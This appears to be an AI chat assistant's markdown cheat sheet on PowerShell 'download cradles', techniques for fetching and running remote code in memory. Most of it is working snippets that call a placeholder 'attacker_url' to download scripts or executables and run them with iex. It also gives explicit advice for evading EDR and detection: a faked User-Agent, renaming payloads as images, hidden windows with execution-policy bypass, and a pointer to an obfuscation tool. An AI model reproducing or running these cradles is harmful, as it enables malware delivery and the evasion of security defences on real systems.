## 🔹 Overview

PowerShell can download and execute remote scripts directly in memory, avoiding writing to disk—useful for stealth and bypassing EDR solutions. These techniques are commonly referred to as **download cradles**.

---

## 📥 In-Memory Execution Techniques (Preferred)

These methods avoid writing to disk:

- `Net.WebClient.DownloadString`
    
- `Net.WebRequest`
    
- `System.Xml.XmlDocument`
    
- COM Objects: `Msxml2.XMLHTTP`, `WinHttp.WinHttpRequest.5.1`, etc.
    

---

## 📂 Disk-Based Execution Techniques

These methods drop files to disk (more detectable):

- `Net.WebClient.DownloadFile`
    
- `BITSAdmin.exe`
    
- `Certutil.exe -urlcache`
    

---

## 🧰 Tools & Classes

- `.NET Classes`
    
    - `System.Net.WebClient`
        
    - `System.Net.WebRequest`
        
    - `System.Xml.XmlDocument`
        
- `COM Objects`
    
    - `Msxml2.XMLHTTP`
        
    - `WinHttp.WinHttpRequest.5.1`
        
    - `Excel.Application`, `Word.Application`, etc.
        
- Obfuscation Tool: [`Invoke-CradleCrafter`](https://github.com/danielbohannon/Invoke-CradleCrafter)
    

---

## 🧪 Method 1: Net.WebClient.DownloadString

### Basic Syntax

```powershell
iex (New-Object Net.WebClient).DownloadString('http://attacker_url/script.ps1')
```

### Multi-line Version

```powershell
$downloader = New-Object System.Net.WebClient
$payload = "http://attacker_url/script.ps1"
$command = $downloader.DownloadString($payload)
iex $command
```

### Evasion Tips

- Use HTTPS to bypass heuristic detection
    
- Rename `.ps1` scripts (e.g., `logo.gif`)
    
- Add a fake User-Agent:
    

```powershell
$downloader.Headers.Add("user-agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
```

---

## 🧪 Method 2: Net.WebClient.DownloadFile (Disk-Based)

### Example

```powershell
$downloader = New-Object System.Net.WebClient
$payload = "http://attacker_url/payload.exe"
$local_file = "C:\programdata\payload.exe"
$downloader.DownloadFile($payload, $local_file)
& $local_file
```

> ⚠️ More detectable—drops artifact on disk

### Proxy Support

```powershell
$proxy = [Net.WebRequest]::GetSystemWebProxy()
$proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
$downloader.Proxy = $proxy
```

---

## 🧪 Method 3: Net.WebRequest

### Example

```powershell
$req = [System.Net.WebRequest]::Create("http://attacker_url/script.ps1")
$res = $req.GetResponse()
iex ([System.IO.StreamReader]($res.GetResponseStream())).ReadToEnd()
```

### Proxy Configuration

```powershell
$proxy = [Net.WebRequest]::GetSystemWebProxy()
$proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
$req.Proxy = $proxy
```

---

## 🧪 Method 4: System.Xml.XmlDocument

### Malicious XML File

```xml
<?xml version="1.0"?>
<command>
  <a>
    <execute>Get-Process</execute>
  </a>
</command>
```

### Execution in PowerShell

```powershell
$xmldoc = New-Object System.Xml.XmlDocument
$xmldoc.Load("http://attacker_URL/file.xml")
iex $xmldoc.command.a.execute
```

---

## 🧪 Method 5: COM Objects

### Msxml2.XMLHTTP

```powershell
$downloader = New-Object -ComObject Msxml2.XMLHTTP
$downloader.open("GET", "http://attacker_url/script.ps1", $false)
$downloader.send()
iex $downloader.responseText
```

### WinHttp.WinHttpRequest.5.1

```powershell
$downloader = New-Object -ComObject "WinHttp.WinHttpRequest.5.1"
$downloader.open("GET", "http://attacker_url/script.ps1", $false)
$downloader.send()
iex $downloader.responseText
```

> ⚠️ Not proxy-aware by default

---

## 🛡️ Execution Flags for Evasion

```bash
powershell.exe -ExecutionPolicy Bypass -Window Hidden -File .\downloader.ps1
```

---

## 🧱 Cradle Obfuscation Tool

### [Invoke-CradleCrafter](https://github.com/danielbohannon/Invoke-CradleCrafter)

- Developed by Daniel Bohannon
    
- Automates obfuscated PowerShell cradle generation
    
- Useful after learning manual techniques
    

---

## 📚 References

- [.NET WebClient Class](https://msdn.microsoft.com/en-us/library/system.net.webclient\(v=vs.110\).aspx)
    
- [WebRequest Class](https://msdn.microsoft.com/en-us/library/system.net.webrequest\(v=vs.110\).aspx)
    
- [XmlDocument Class](https://msdn.microsoft.com/en-us/library/system.xml.xmldocument\(v=vs.110\).aspx)
    
- [Invoke-Expression](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression)
    

---

Would you like this note exported to a Markdown file?